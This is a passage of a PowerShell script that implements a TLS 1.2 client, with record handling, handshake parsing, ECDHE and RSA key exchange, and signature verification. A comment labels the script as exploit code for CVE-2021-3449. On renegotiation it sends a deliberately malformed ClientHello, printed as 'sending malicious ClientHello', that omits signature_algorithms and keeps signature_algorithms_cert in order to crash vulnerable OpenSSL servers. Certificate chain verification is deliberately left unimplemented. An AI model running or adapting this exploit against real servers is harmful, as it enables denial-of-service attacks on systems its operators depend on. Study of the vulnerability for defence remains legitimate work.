    $n = 0
    $i = 0
    while ($i -lt $Data.Length) {
        $m = [Math]::Min($Data.Length - $i, $script:MAX_PLAINTEXT)
        $chunk = $Data[$i..($i + $m - 1)]

        $vers = $Conn.vers
        if ($vers -eq 0) { $vers = $script:VERSION_TLS10 }
        $header = [byte[]]@($RecordType, [byte]($vers -shr 8), [byte]($vers -band 0xff),
            [byte](($m -shr 8) -band 0xff), [byte]($m -band 0xff))

        $cipher = $Conn.output.cipher
        if ($null -eq $cipher) {
            $record = Join-ByteArrays $header $chunk
        }
        else {
            $explicit = $null
            $eref = [ref]$explicit
            $payload = $cipher.Seal($Conn.vers, $Conn.output.seq, $header, $RecordType, $chunk, $Conn.output.fixedCbcIv, $eref)
            # Go updates the header length AFTER sealing to cover nonce+MAC
            $header[3] = [byte](($payload.Length -shr 8) -band 0xff)
            $header[4] = [byte]($payload.Length -band 0xff)
            $record = Join-ByteArrays $header $payload
            Invoke-IncSeq $Conn.output
        }

        if ($Conn.buffering) {
            $Conn.sendBuf.AddRange([byte[]]$record)
        }
        else {
            $Conn.stream.Write($record, 0, $record.Length)
        }
        $n += $m
        $i += $m
    }

    if ($RecordType -eq $script:RECORD_CHANGE_CIPHER_SPEC) {
        Invoke-ChangeCipherSpec $Conn 'output'
    }
    $n
}

function Invoke-WriteRecord($Conn, [byte]$RecordType, [byte[]]$Data) {
    Invoke-WriteRecordLocked $Conn $RecordType $Data
}

function Invoke-Flush($Conn) {
    if ($Conn.sendBuf.Count -eq 0) { return }
    $buf = $Conn.sendBuf.ToArray()
    $Conn.sendBuf.Clear()
    $Conn.buffering = $false
    $Conn.stream.Write($buf, 0, $buf.Length)
}

function Invoke-ReadRecordOrCCS($Conn, [bool]$ExpectChangeCipherSpec) {
    if ($null -ne $Conn.input.err) { throw $Conn.input.err }
    $handshakeComplete = $Conn.handshakeComplete

    Invoke-ReadFromUntil $Conn 5
    $hdr = $Conn.rawInput.GetRange(0, 5).ToArray()
    $typ = $hdr[0]

    $vers = ([uint16]$hdr[1] -shl 8) -bor [uint16]$hdr[2]
    $n = ([int]$hdr[3] -shl 8) -bor [int]$hdr[4]
    if ($Conn.haveVers -and $vers -ne $Conn.vers) {
        $e = Invoke-SendAlertLocked $Conn 70
        throw (Set-HalfConnError $Conn 'input' (New-MessageError ("tls: received record with version " +
            ('{0:x2}{1:x2}' -f $hdr[1], $hdr[2]) + " when expecting version " + ('{0:x4}' -f $Conn.vers))))
    }
    if (-not $Conn.haveVers) {
        if (($typ -ne $script:RECORD_ALERT -and $typ -ne $script:RECORD_HANDSHAKE) -or $vers -ge 0x1000) {
            throw (Set-HalfConnError $Conn 'input' (New-MessageError 'tls: first record does not look like a TLS handshake'))
        }
    }
    Invoke-ReadFromUntil $Conn (5 + $n)
    $record = $Conn.rawInput.GetRange(0, 5 + $n).ToArray()
    $Conn.rawInput.RemoveRange(0, 5 + $n)

    $cipher = $Conn.input.cipher
    if ($null -eq $cipher) {
        $data = $record[5..($record.Length - 1)]
    }
    else {
        $plain = $cipher.Open($Conn.vers, $Conn.input.seq, [byte[]]$record, [byte[]]$record[5..($record.Length - 1)], $Conn.input.fixedCbcIv)
        if ($null -eq $plain) {
            $e = Invoke-SendAlertLocked $Conn 20
            throw (Set-HalfConnError $Conn 'input' $e)
        }
        $data = $plain
        Invoke-IncSeq $Conn.input
    }
    if ($data.Length -gt $script:MAX_PLAINTEXT) {
        $e = Invoke-SendAlertLocked $Conn 22
        throw (Set-HalfConnError $Conn 'input' $e)
    }
    if ($null -eq $cipher -and $typ -eq $script:RECORD_APPLICATION_DATA) {
        $e = Invoke-SendAlertLocked $Conn 10
        throw (Set-HalfConnError $Conn 'input' $e)
    }

    if ($typ -ne $script:RECORD_ALERT -and $typ -ne $script:RECORD_CHANGE_CIPHER_SPEC -and $data.Length -gt 0) {
        $Conn.retryCount = 0
    }

    switch ($typ) {
        $script:RECORD_ALERT {
            if ($data.Length -ne 2) {
                $e = Invoke-SendAlertLocked $Conn 10
                throw (Set-HalfConnError $Conn 'input' $e)
            }
            if ($data[1] -eq 0) {
                throw (Set-HalfConnError $Conn 'input' (New-MessageError 'EOF'))
            }
            if ($data[0] -eq 1) {
                return Invoke-ReadRecordOrCCS $Conn $ExpectChangeCipherSpec
            }
            if ($data[0] -eq 2) {
                throw (Set-HalfConnError $Conn 'input' (New-RemoteAlertError $data[1]))
            }
            $e = Invoke-SendAlertLocked $Conn 10
            throw (Set-HalfConnError $Conn 'input' $e)
        }
        $script:RECORD_CHANGE_CIPHER_SPEC {
            if ($data.Length -ne 1 -or $data[0] -ne 1) {
                $e = Invoke-SendAlertLocked $Conn 50
                throw (Set-HalfConnError $Conn 'input' $e)
            }
            if ($Conn.hand.Count -gt 0) {
                $e = Invoke-SendAlertLocked $Conn 10
                throw (Set-HalfConnError $Conn 'input' $e)
            }
            if (-not $ExpectChangeCipherSpec) {
                $e = Invoke-SendAlertLocked $Conn 10
                throw (Set-HalfConnError $Conn 'input' $e)
            }
            Invoke-ChangeCipherSpec $Conn 'input'
        }
        $script:RECORD_APPLICATION_DATA {
            if (-not $handshakeComplete -or $ExpectChangeCipherSpec) {
                $e = Invoke-SendAlertLocked $Conn 10
                throw (Set-HalfConnError $Conn 'input' $e)
            }
            if ($data.Length -eq 0) {
                $Conn.retryCount++
                if ($Conn.retryCount -gt $script:MAX_USELESS_RECORDS) {
                    $null = Invoke-SendAlertLocked $Conn 10
                    throw (Set-HalfConnError $Conn 'input' (New-MessageError 'tls: too many ignored records'))
                }
                return Invoke-ReadRecordOrCCS $Conn $ExpectChangeCipherSpec
            }
        }
        $script:RECORD_HANDSHAKE {
            if ($data.Length -eq 0 -or $ExpectChangeCipherSpec) {
                $e = Invoke-SendAlertLocked $Conn 10
                throw (Set-HalfConnError $Conn 'input' $e)
            }
            $Conn.hand.AddRange([byte[]]$data)
        }
        default {
            $e = Invoke-SendAlertLocked $Conn 10
            throw (Set-HalfConnError $Conn 'input' $e)
        }
    }
}

function Invoke-ReadRecord($Conn) { Invoke-ReadRecordOrCCS $Conn $false }
function Invoke-ReadChangeCipherSpec($Conn) { Invoke-ReadRecordOrCCS $Conn $true }

function Invoke-ReadHandshake($Conn) {
    while ($Conn.hand.Count -lt 4) { Invoke-ReadRecord $Conn }
    $head = $Conn.hand[0..3]
    $n = ([int]$head[1] -shl 16) -bor ([int]$head[2] -shl 8) -bor [int]$head[3]
    if ($n -gt $script:MAX_HANDSHAKE) {
        $null = Invoke-SendAlertLocked $Conn 80
        throw (Set-HalfConnError $Conn 'input' (New-MessageError "tls: handshake message of length $n bytes exceeds maximum of $($script:MAX_HANDSHAKE) bytes"))
    }
    while ($Conn.hand.Count -lt 4 + $n) { Invoke-ReadRecord $Conn }
    $data = $Conn.hand.GetRange(0, 4 + $n).ToArray()
    $Conn.hand.RemoveRange(0, 4 + $n)

    $vers = $Conn.vers
    $result = @{ type = $data[0]; data = $data; goType = $null }
    switch ($data[0]) {
        $script:TYPE_HELLO_REQUEST { $result.goType = 'helloRequest' }
        $script:TYPE_CLIENT_HELLO { $result.goType = 'clientHello' }
        $script:TYPE_SERVER_HELLO { $result.goType = 'serverHello' }
        $script:TYPE_NEW_SESSION_TICKET { $result.goType = 'newSessionTicket' }
        $script:TYPE_CERTIFICATE { $result.goType = 'certificate' }
        $script:TYPE_CERTIFICATE_REQUEST { $result.goType = 'certificateRequest' }
        $script:TYPE_CERTIFICATE_STATUS { $result.goType = 'certificateStatus' }
        $script:TYPE_SERVER_KEY_EXCHANGE { $result.goType = 'serverKeyExchange' }
        $script:TYPE_SERVER_HELLO_DONE { $result.goType = 'serverHelloDone' }
        $script:TYPE_CLIENT_KEY_EXCHANGE { $result.goType = 'clientKeyExchange' }
        $script:TYPE_CERTIFICATE_VERIFY { $result.goType = 'certificateVerify' }
        $script:TYPE_FINISHED { $result.goType = 'finished' }
        8 { $result.goType = 'encryptedExtensions' }
        5 { $result.goType = 'endOfEarlyData' }
        24 { $result.goType = 'keyUpdate' }
        default {
            $e = Invoke-SendAlertLocked $Conn 10
            throw (Set-HalfConnError $Conn 'input' $e)
        }
    }
    # validate unmarshalability where the reference does
    $parsed = switch ($result.goType) {
        'serverHello' { Read-ServerHelloMessage $data }
        'certificate' { Read-CertificateMessage $data }
        'certificateStatus' { Read-CertificateStatusMessage $data }
        'serverKeyExchange' { Read-ServerKeyExchangeMessage $data }
        'certificateRequest' { Read-CertificateRequestMessage $data ($vers -ge $script:VERSION_TLS12) }
        'newSessionTicket' { Read-NewSessionTicketMessage $data }
        'finished' { Read-FinishedMessage $data }
        'certificateVerify' { Read-CertificateVerifyMessage $data ($vers -ge $script:VERSION_TLS12) }
        'clientHello' { Read-ClientHelloMessage $data }
        'encryptedExtensions' { Read-EncryptedExtensionsMessage $data }
        'endOfEarlyData' { Read-EndOfEarlyDataMessage $data }
        'keyUpdate' { Read-KeyUpdateMessage $data }
        'helloRequest' { Read-HelloRequestMessage $data }
        default { $true }
    }
    if ($null -eq $parsed -or ($parsed -is [bool] -and -not $parsed)) {
        $e = Invoke-SendAlertLocked $Conn 10
        throw (Set-HalfConnError $Conn 'input' $e)
    }
    $result.parsed = $parsed
    $result
}

# ------------------------------------------------------------ handshake client

function Get-HostnameInSNI([string]$Name) {
    $host2 = $Name
    if ($host2.Length -gt 0 -and $host2.StartsWith('[') -and $host2.EndsWith(']')) {
        $host2 = $host2.Substring(1, $host2.Length - 2)
    }
    if ($host2.Contains('%')) {
        $i = $host2.LastIndexOf('%')
        if ($i -gt 0) { $host2 = $host2.Substring(0, $i) }
    }
    $isIp = $false
    $ipTest = $null
    if ([System.Net.IPAddress]::TryParse($host2, [ref]$ipTest)) { $isIp = $true }
    if ($isIp) { return '' }
    $name = $Name
    while ($name.Length -gt 0 -and $name.EndsWith('.')) {
        $name = $name.Substring(0, $name.Length - 1)
    }
    $name
}

function New-MakeClientHello($Conn, [int]$Handshakes) {
    $config = $Conn.config
    if ($config.serverName.Length -eq 0 -and -not $config.insecureSkipVerify) {
        throw (New-MessageError 'tls: either ServerName or InsecureSkipVerify must be specified in the tls.Config')
    }
    $supportedVersions = @(0x0303, 0x0302, 0x0301)
    if ($config.minVersion -ne 0 -or $config.maxVersion -ne 0) {
        $supportedVersions = @($supportedVersions | Where-Object {
                ($config.minVersion -eq 0 -or $_ -ge $config.minVersion) -and
                ($config.maxVersion -eq 0 -or $_ -le $config.maxVersion)
            })
        if ($supportedVersions.Count -eq 0) {
            throw (New-MessageError 'tls: no supported versions satisfy MinVersion and MaxVersion')
        }
    }
    $clientHelloVersion = [uint16]$supportedVersions[0]
    if ($clientHelloVersion -gt $script:VERSION_TLS12) { $clientHelloVersion = $script:VERSION_TLS12 }

    $random = Get-RandomBytes 32
    $sessionId = Get-RandomBytes 32
    $secureReneg = [byte[]]::new(0)
    if ($Handshakes -gt 0) { $secureReneg = $Conn.clientFinished }

    # CVE-2021-3449 exploit code: the renegotiation hello omits
    # supported_signature_algorithms (ext 13) but carries
    # supported_signature_algorithms_cert (ext 50).
    $withSigAlgs = ($Handshakes -eq 0)
    $withSigAlgsCert = ($Handshakes -gt 0)
    if ($clientHelloVersion -ge $script:VERSION_TLS12) {
        if ($Handshakes -eq 0) {
            [Console]::Error.WriteLine('sending initial ClientHello')
        }
        else {
            [Console]::Error.WriteLine('sending malicious ClientHello')
        }
    }

    $hello = New-ClientHelloMessage $clientHelloVersion $random $sessionId `
        (Get-HostnameInSNI $config.serverName) $secureReneg $withSigAlgs $withSigAlgsCert

    @{ hello = $hello; random = $random; version = $clientHelloVersion }
}

function Invoke-PickCipherSuite($Conn, $Hello, $ServerHello) {
    $suite = Get-SuiteById $ServerHello.cipherSuite
    $offered = Get-DefaultSuiteIds
    if ($null -eq $suite -or -not ($offered -contains $ServerHello.cipherSuite)) {
        $null = Invoke-SendAlertLocked $Conn 40
        throw (New-MessageError 'tls: server chose an unconfigured cipher suite')
    }
    $Conn.cipherSuite = $ServerHello.cipherSuite
    $suite
}

function Invoke-EstablishKeys($Conn, $Suite, $MasterSecret, $ClientRandom, $ServerRandom) {
    $sha384 = $Suite.flags -contains 'sha384'
    $alg = Get-PRFAlg $Conn.vers $sha384
    $macLen = $Suite.mac
    $keyLen = $Suite.key
    $ivLen = $Suite.iv
    $keyBlock = [byte[]]::new(2 * $macLen + 2 * $keyLen + 2 * $ivLen)
    Invoke-PRF $keyBlock $Conn.vers $sha384 $MasterSecret $script:KEY_EXPANSION_LABEL (Join-ByteArrays $ServerRandom $ClientRandom)

    $off = 0
    $clientMacKey = $keyBlock[$off..($off + $macLen - 1)]; $off += $macLen
    $serverMacKey = $keyBlock[$off..($off + $macLen - 1)]; $off += $macLen
    $clientKey = $keyBlock[$off..($off + $keyLen - 1)]; $off += $keyLen
    $serverKey = $keyBlock[$off..($off + $keyLen - 1)]; $off += $keyLen
    $clientIv = $keyBlock[$off..($off + $ivLen - 1)]; $off += $ivLen
    $serverIv = $keyBlock[$off..($off + $ivLen - 1)]

    Invoke-PrepareCipherSpec $Conn 'output' $Conn.vers (New-BulkCipher $Suite $clientKey $clientIv $clientMacKey 'write') $clientIv
    Invoke-PrepareCipherSpec $Conn 'input' $Conn.vers (New-BulkCipher $Suite $serverKey $serverIv $serverMacKey 'read') $serverIv
}

function Invoke-VerifyServerCertificate($Conn, $Config, [byte[][]]$Certificates) {
    $certs = [System.Collections.Generic.List[object]]::new()
    foreach ($der in $Certificates) {
        $cert = $null
        try { $cert = [System.Security.Cryptography.X509Certificates.X509Certificate2]::new([byte[]]$der) }
        catch {
            $null = Invoke-SendAlertLocked $Conn 42
            throw (New-MessageError "tls: failed to parse certificate from server: certificate parse error")
        }
        $certs.Add($cert)
    }

    if (-not $Config.insecureSkipVerify) {
        $null = Invoke-SendAlertLocked $Conn 42
        throw (New-MessageError 'tls: chain verification is not implemented in this script')
    }

    $leaf = $certs[0]
    $key = $null
    # extension methods must be invoked via their static class in PowerShell
    $rsaKey = [System.Security.Cryptography.X509Certificates.RSACertificateExtensions]::GetRSAPublicKey($leaf)
    if ($null -ne $rsaKey) {
        $key = @{ kind = 'rsa'; rsa = $rsaKey }
    }
    else {
        $ecKey = [System.Security.Cryptography.X509Certificates.ECDsaCertificateExtensions]::GetECDsaPublicKey($leaf)
        if ($null -ne $ecKey) {
            $key = @{ kind = 'ecdsa'; ec = $ecKey }
        }
        else {
            $null = Invoke-SendAlertLocked $Conn 43
            throw (New-MessageError "tls: server's certificate contains an unsupported type of public key")
        }
    }
    , @{ certs = $certs.ToArray(); key = $key }
}

# hashForServerKeyExchange: for >= TLS 1.2 the hash of the joined slices;
# Ed25519 signs the concatenation; pre-1.2 uses MD5+SHA1 (RSA) or SHA1 (ECDSA)
function Get-SkeSignatureHash([string]$SigKind, [byte[]]$ClientRandom, [byte[]]$ServerRandom, [byte[]]$ServerEcdheParams) {
    if ($SigKind -eq 'ed25519') {
        return , (Join-ByteArrays $ClientRandom $ServerRandom $ServerEcdheParams)
    }
    $joined = Join-ByteArrays $ClientRandom $ServerRandom $ServerEcdheParams
    $alg = switch ($SigKind) {
        'pkcs1-sha256' { 'SHA256' }
        'pkcs1-sha384' { 'SHA384' }
        'pkcs1-sha512' { 'SHA512' }
        'pkcs1-sha1' { 'SHA1' }
        'pss-sha256' { 'SHA256' }
        'pss-sha384' { 'SHA384' }
        'pss-sha512' { 'SHA512' }
        'ecdsa-sha256' { 'SHA256' }
        'ecdsa-sha384' { 'SHA384' }
        'ecdsa-sha512' { 'SHA512' }
        'ecdsa-sha1' { 'SHA1' }
        default { 'SHA256' }
    }
    $h = switch ($alg) {
        'SHA256' { [System.Security.Cryptography.SHA256]::Create() }
        'SHA384' { [System.Security.Cryptography.SHA384]::Create() }
        'SHA512' { [System.Security.Cryptography.SHA512]::Create() }
        'SHA1' { [System.Security.Cryptography.SHA1]::Create() }
    }
    try { $h.ComputeHash($joined) } finally { $h.Dispose() }
}

# returns sigKind and verifies; throws with the reference error text on failure
function Invoke-VerifyHandshakeSignature($CertKey, [string]$SigKind, [byte[]]$Signed, [byte[]]$Sig) {
    if ($SigKind -like 'pkcs1-*') {
        if ($CertKey.kind -ne 'rsa') {
            throw (New-MessageError 'tls: invalid signature by the server certificate: expected an RSA public key')
        }
        $alg = switch ($SigKind) {
            'pkcs1-sha256' { [System.Security.Cryptography.HashAlgorithmName]::SHA256 }
            'pkcs1-sha384' { [System.Security.Cryptography.HashAlgorithmName]::SHA384 }
            'pkcs1-sha512' { [System.Security.Cryptography.HashAlgorithmName]::SHA512 }
            'pkcs1-sha1' { [System.Security.Cryptography.HashAlgorithmName]::SHA1 }
        }
        # `Signed` is already the digest: verify via the raw PKCS1v15 path
        $params = $CertKey.rsa.ExportParameters($false)
        $n = Get-BigIntFromBE $params.Modulus
        $e = Get-BigIntFromBE $params.Exponent
        $s = Get-BigIntFromBE $Sig
        if ($s -ge $n) { throw (New-MessageError 'tls: invalid signature by the server certificate: crypto/rsa: verification error') }
        $m = [bigint]::ModPow($s, $e, $n)
        $k = $params.Modulus.Length
        $mb = $m.ToByteArray()  # signed LE
        $em = [byte[]]::new($k)
        for ($i = 0; $i -lt [Math]::Min($mb.Length, $k); $i++) { $em[$i] = $mb[$i] }
        $em = [byte[]]($em | Select-Object -First 1)
        # rebuild em as big-endian
        $em = Get-BytesBE $m $k
        $prefix = switch ($SigKind) {
            'pkcs1-sha256' { ConvertFrom-HexString '3031300d060960864801650304020105000420' }
            'pkcs1-sha384' { ConvertFrom-HexString '3041300e060960864801650304020205000430' }
            'pkcs1-sha512' { ConvertFrom-HexString '3051300d060960864801650304020305000440' }
            'pkcs1-sha1' { ConvertFrom-HexString '3021300906052b0e03021a05000414' }
            'pkcs1-md5sha1' { [byte[]]::new(0) }
        }
        $digestInfo = Join-ByteArrays $prefix $Signed
        if ($em[0] -ne 0x00 -or $em[1] -ne 0x01) { throw (New-MessageError 'tls: invalid signature by the server certificate: crypto/rsa: verification error') }
        $psEnd = $k - $digestInfo.Length - 1
        if ($psEnd -lt 8) { throw (New-MessageError 'tls: invalid signature by the server certificate: crypto/rsa: verification error') }
        if ($em[$psEnd] -ne 0x00) { throw (New-MessageError 'tls: invalid signature by the server certificate: crypto/rsa: verification error') }
        for ($i = 2; $i -lt $psEnd; $i++) {
            if ($em[$i] -ne 0xff) { throw (New-MessageError 'tls: invalid signature by the server certificate: crypto/rsa: verification error') }
        }
        for ($i = 0; $i -lt $digestInfo.Length; $i++) {
            if ($em[$psEnd + 1 + $i] -ne $digestInfo[$i]) {
                throw (New-MessageError 'tls: invalid signature by the server certificate: crypto/rsa: verification error')
            }
        }
        return
    }
    if ($SigKind -like 'pss-*') {
        # manual EMSA-PSS-VERIFY: .NET Framework RSACryptoServiceProvider
        # cannot verify PSS signatures
        if ($CertKey.kind -ne 'rsa') {
            throw (New-MessageError 'tls: invalid signature by the server certificate: expected an RSA public key')
        }
        $alg = switch ($SigKind) {
            'pss-sha256' { 'SHA256' }
            'pss-sha384' { 'SHA384' }
            'pss-sha512' { 'SHA512' }
        }
        Invoke-VerifyRsaPss $CertKey.rsa $alg $Signed $Sig
        return
    }
    if ($SigKind -like 'ecdsa-*') {
        if ($CertKey.kind -ne 'ecdsa') {
            throw (New-MessageError 'tls: invalid signature by the server certificate: expected an ECDSA public key')
        }
        $alg = switch ($SigKind) {
            'ecdsa-sha256' { [System.Security.Cryptography.HashAlgorithmName]::SHA256 }
            'ecdsa-sha384' { [System.Security.Cryptography.HashAlgorithmName]::SHA384 }
            'ecdsa-sha512' { [System.Security.Cryptography.HashAlgorithmName]::SHA512 }
            'ecdsa-sha1' { [System.Security.Cryptography.HashAlgorithmName]::SHA1 }
        }
        $ok = $CertKey.ec.VerifyHash($Signed, $Sig, $alg)
        if (-not $ok) { throw (New-MessageError 'tls: invalid signature by the server certificate: ECDSA verification failure') }
        return
    }
    throw (New-MessageError 'tls: invalid signature by the server certificate: internal error: unknown signature type')
}


# manual EMSA-PSS-VERIFY (RFC 8017) with MGF1; salt length = hash length
# (matches Go's PSSSaltLengthEqualsHash used by the reference client)
function Invoke-Mgf1([byte[]]$Seed, [int]$MaskLen, [string]$HashAlg) {
    $out = [System.Collections.Generic.List[byte]]::new()
    $hLen = (Get-HashSize $HashAlg)
    $counter = 0
    while ($out.Count -lt $MaskLen) {
        $c = [byte[]]@([byte](($counter -shr 24) -band 0xff), [byte](($counter -shr 16) -band 0xff), [byte](($counter -shr 8) -band 0xff), [byte]($counter -band 0xff))
        $h = Get-ManagedHash $HashAlg
        try { $null = $h.TransformBlock($Seed, 0, $Seed.Length, $null, 0); $null = $h.TransformFinalBlock($c, 0, 4); $out.AddRange($h.Hash) }
        finally { $h.Dispose() }
        $counter++
    }
    return $out.GetRange(0, $MaskLen).ToArray()
}

function Get-HashSize([string]$HashAlg) {
    switch ($HashAlg) {
        'SHA256' { 32 }
        'SHA384' { 48 }
        'SHA512' { 64 }
        'SHA1' { 20 }
        default { throw "unknown hash $HashAlg" }
    }
}

function Get-ManagedHash([string]$HashAlg) {
    switch ($HashAlg) {
        'SHA256' { [System.Security.Cryptography.SHA256]::Create() }
        'SHA384' { [System.Security.Cryptography.SHA384]::Create() }
        'SHA512' { [System.Security.Cryptography.SHA512]::Create() }
        'SHA1' { [System.Security.Cryptography.SHA1]::Create() }
        default { throw "unknown hash $HashAlg" }
    }
}

function Invoke-VerifyRsaPss($Rsa, [string]$HashAlg, [byte[]]$MHash, [byte[]]$Sig) {
    $params = $Rsa.ExportParameters($false)
    $n = Get-BigIntFromBE $params.Modulus
    $e = Get-BigIntFromBE $params.Exponent
    $fail = New-MessageError 'tls: invalid signature by the server certificate: crypto/rsa: verification error'

    $k = $params.Modulus.Length
    $hLen = (Get-HashSize $HashAlg)
    $sLen = $hLen   # Go PSSSaltLengthEqualsHash

    $s = Get-BigIntFromBE $Sig
    if ($s -ge $n) { throw $fail }
    $m = [bigint]::ModPow($s, $e, $n)
    $em = Get-BytesBE $m $k

    # RSA moduli always have their top bit set: modBits = 8*k
    $modBits = 8 * $k
    $emBits = $modBits - 1
    $emLen = [int][Math]::Ceiling($emBits / 8)

    $topBits = 8 * $emLen - $emBits
    if ($emLen -lt $hLen + $sLen + 2) { throw $fail }
    if ($topBits -gt 0 -and (($em[0] -shr (8 - $topBits)) -ne 0)) { throw $fail }
    if ($em[$emLen - 1] -ne 0xbc) { throw $fail }

    $dbLen = $emLen - $hLen - 1
    $maskedDb = $em[0..($dbLen - 1)]
    $h = $em[$dbLen..($dbLen + $hLen - 1)]

    $dbMask = Invoke-Mgf1 $h $dbLen $HashAlg
    $db = [byte[]]::new($dbLen)
    for ($i = 0; $i -lt $dbLen; $i++) { $db[$i] = $maskedDb[$i] -bxor $dbMask[$i] }
    for ($i = 0; $i -lt (8 * $emLen - $emBits); $i++) {
        if ($i -ge 8) { break }
        $db[0] = $db[0] -band (-bnot ([byte]0x80 -shr $i) -band 0xff)
    }
    # simplest correct form for our parameters (topBits = 1):
    if ($topBits -eq 1) { $db[0] = $db[0] -band 0x7f }

    $psLen = $dbLen - $sLen - 1
    for ($i = 0; $i -lt $psLen; $i++) {
        if ($db[$i] -ne 0x00) { throw $fail }
    }
    if ($db[$psLen] -ne 0x01) { throw $fail }
    $salt = $db[($dbLen - $sLen)..($dbLen - 1)]

    $mPrime = [System.Collections.Generic.List[byte]]::new()
    $mPrime.AddRange([byte[]]::new(8))
    $mPrime.AddRange([byte[]]$MHash)
    $mPrime.AddRange([byte[]]$salt)
    $h2 = Get-ManagedHash $HashAlg
    try { $hPrime = $h2.ComputeHash($mPrime.ToArray()) } finally { $h2.Dispose() }
    for ($i = 0; $i -lt $hLen; $i++) {
        if ($h[$i] -ne $hPrime[$i]) { throw $fail }
    }
}

# map the TLS signature scheme to our kind; returns '' if unsupported
function Get-SigKindFromScheme([uint16]$Scheme) {
    switch ($Scheme) {
        0x0401 { 'pkcs1-sha256' }
        0x0501 { 'pkcs1-sha384' }
        0x0601 { 'pkcs1-sha512' }
        0x0201 { 'pkcs1-sha1' }
        0x0804 { 'pss-sha256' }
        0x0805 { 'pss-sha384' }
        0x0806 { 'pss-sha512' }
        0x0403 { 'ecdsa-sha256' }
        0x0503 { 'ecdsa-sha384' }
        0x0603 { 'ecdsa-sha512' }
        0x0203 { 'ecdsa-sha1' }
        default { '' }
    }
}

# --------------------------------------------------- ECDHE client-side (pure)

function Invoke-ProcessServerKeyExchange($Conn, $CertInfo, $Hello, $ServerHello, [byte[]]$SkxKey, $Suite) {
    if ($SkxKey.Length -lt 4) { throw (New-MessageError 'tls: invalid ServerKeyExchange message') }
    if ($SkxKey[0] -ne 3) { throw (New-MessageError 'tls: server selected unsupported curve') }
    $curveId = ([uint16]$SkxKey[1] -shl 8) -bor [uint16]$SkxKey[2]

    $publicLen = $SkxKey[3]
    if ($publicLen + 4 -gt $SkxKey.Length) { throw (New-MessageError 'tls: invalid ServerKeyExchange message') }
    $serverEcdheParams = $SkxKey[0..(3 + $publicLen)]
    $publicKey = $SkxKey[4..(3 + $publicLen)]

    $sig = $SkxKey[(4 + $publicLen)..($SkxKey.Length - 1)]
    if ($sig.Length -lt 2) { throw (New-MessageError 'tls: invalid ServerKeyExchange message') }

    $sigKind = $null
    $signed = $null
    if ($Conn.vers -ge $script:VERSION_TLS12) {
        $signatureAlgorithm = ([uint16]$sig[0] -shl 8) -bor [uint16]$sig[1]
        $sig = $sig[2..($sig.Length - 1)]
        if ($sig.Length -lt 2) { throw (New-MessageError 'tls: invalid ServerKeyExchange message') }
        if (-not ($script:SUPPORTED_SIG_ALGS -contains $signatureAlgorithm)) {
            throw (New-MessageError 'tls: certificate used with invalid signature algorithm')
        }
        $sigKind = Get-SigKindFromScheme $signatureAlgorithm
        if ('' -eq $sigKind) {
            throw (New-MessageError 'tls: invalid signature by the server certificate: unsupported signature algorithm: ' + ('{0:x4}' -f $signatureAlgorithm))
        }
    }
    else {
        if ($CertInfo.key.kind -eq 'rsa') { $sigKind = 'pkcs1-md5sha1' }
        else { $sigKind = 'ecdsa-sha1' }
    }

    if (($sigKind -like 'pkcs1-*' -or $sigKind -like 'pss-*') -ne ($Suite.ka -eq 'ecdhe-rsa')) {
        throw (New-MessageError 'tls: invalid ServerKeyExchange message')
    }

    $sigLen = ([int]$sig[0] -shl 8) -bor [int]$sig[1]
    if ($sigLen + 2 -ne $sig.Length) { throw (New-MessageError 'tls: invalid ServerKeyExchange message') }
    $sig = $sig[2..(1 + $sigLen)]

    # generate our ephemeral key and compute the shared premaster secret
    $preMaster = $null
    $publicPoint = $null
    if ($curveId -eq 0x001d) {
        # X25519
        $priv = Get-RandomBytes 32
        $ourPub = Invoke-X25519 $priv (ConvertFrom-HexString ('09' + '00' * 31))
        $shared = Invoke-X25519 $priv $publicKey
        $preMaster = $shared
        $publicPoint = $ourPub
    }
    else {
        $curveName = switch ($curveId) {
            0x0017 { 'P-256' }
            0x0018 { 'P-384' }
            0x0019 { 'P-521' }
            default { throw (New-MessageError 'tls: server selected unsupported curve') }
        }
        $c = $script:NIST_CURVES[$curveName]
        # generate key pair with .NET, scalar-multiply with pure math
        $ecCurve = switch ($curveName) {
            'P-256' { [System.Security.Cryptography.ECCurve+NamedCurves]::nistP256 }
            'P-384' { [System.Security.Cryptography.ECCurve+NamedCurves]::nistP384 }
            'P-521' { [System.Security.Cryptography.ECCurve+NamedCurves]::nistP521 }
        }
        $ecdh = [System.Security.Cryptography.ECDiffieHellman]::Create($ecCurve)
        try {
            $params = $ecdh.ExportParameters($true)
            $d = Get-BigIntFromBE $params.D
            $ourPub = Join-ByteArrays ([byte]0x04) (Get-BytesBE (Get-BigIntFromBE $params.Q.X) $c.size) (Get-BytesBE (Get-BigIntFromBE $params.Q.Y) $c.size)

            # parse server point: uncompressed 0x04 || X || Y
            if ($publicKey.Length -ne 1 + 2 * $c.size -or $publicKey[0] -ne 4) {
                throw (New-MessageError 'tls: invalid ServerKeyExchange message')
            }
            $qx = Get-BigIntFromBE $publicKey[1..$c.size]
            $qy = Get-BigIntFromBE $publicKey[($c.size + 1)..(2 * $c.size)]
            # on-curve check (matches Go elliptic.Unmarshal)
            $y2 = ($qy * $qy) % $c.p
            $x3 = (($qx * $qx * $qx) + $c.a * $qx + $c.b) % $c.p
            while ($x3 -lt 0) { $x3 += $c.p }
            if ($y2 -ne $x3) { throw (New-MessageError 'tls: invalid ServerKeyExchange message') }

            $shared = Invoke-ECScalarMult $c $d @{ x = $qx; y = $qy }
            if ($null -eq $shared) { throw (New-MessageError 'tls: invalid ServerKeyExchange message') }
            $preMaster = Get-BytesBE $shared.x $c.size
            $publicPoint = $ourPub
        }
        finally { $ecdh.Dispose() }
    }

    $signed = Get-SkeSignatureHash $sigKind $Hello.random $ServerHello.random $serverEcdheParams
    try {
        Invoke-VerifyHandshakeSignature $CertInfo.key $sigKind $signed $sig
    }
    catch [TlsError] {
        throw (New-MessageError ('tls: invalid signature by the server certificate: ' +
            $_.Exception.Rendered))
    }

    $ckx = [System.Collections.Generic.List[byte]]::new()
    $ckx.Add([byte]$publicPoint.Length)
    $ckx.AddRange([byte[]]$publicPoint)

    @{ preMaster = $preMaster; ckx = $ckx.ToArray() }
}

function Invoke-RsaClientKeyExchange($Conn, $Hello, $CertInfo) {
    $preMaster = [byte[]]::new(48)
    $preMaster[0] = [byte](($Hello.version -shr 8) -band 0xff)
    $preMaster[1] = [byte]($Hello.version -band 0xff)
    $rand = Get-RandomBytes 46
    [Array]::Copy($rand, 0, $preMaster, 2, 46)

    if ($CertInfo.key.kind -ne 'rsa') {
        # the reference does an interface conversion that panics here; the
        # script aborts with a fatal internal error text instead
        [Console]::Error.WriteLine('panic: interface conversion: interface {} is not *rsa.PublicKey')
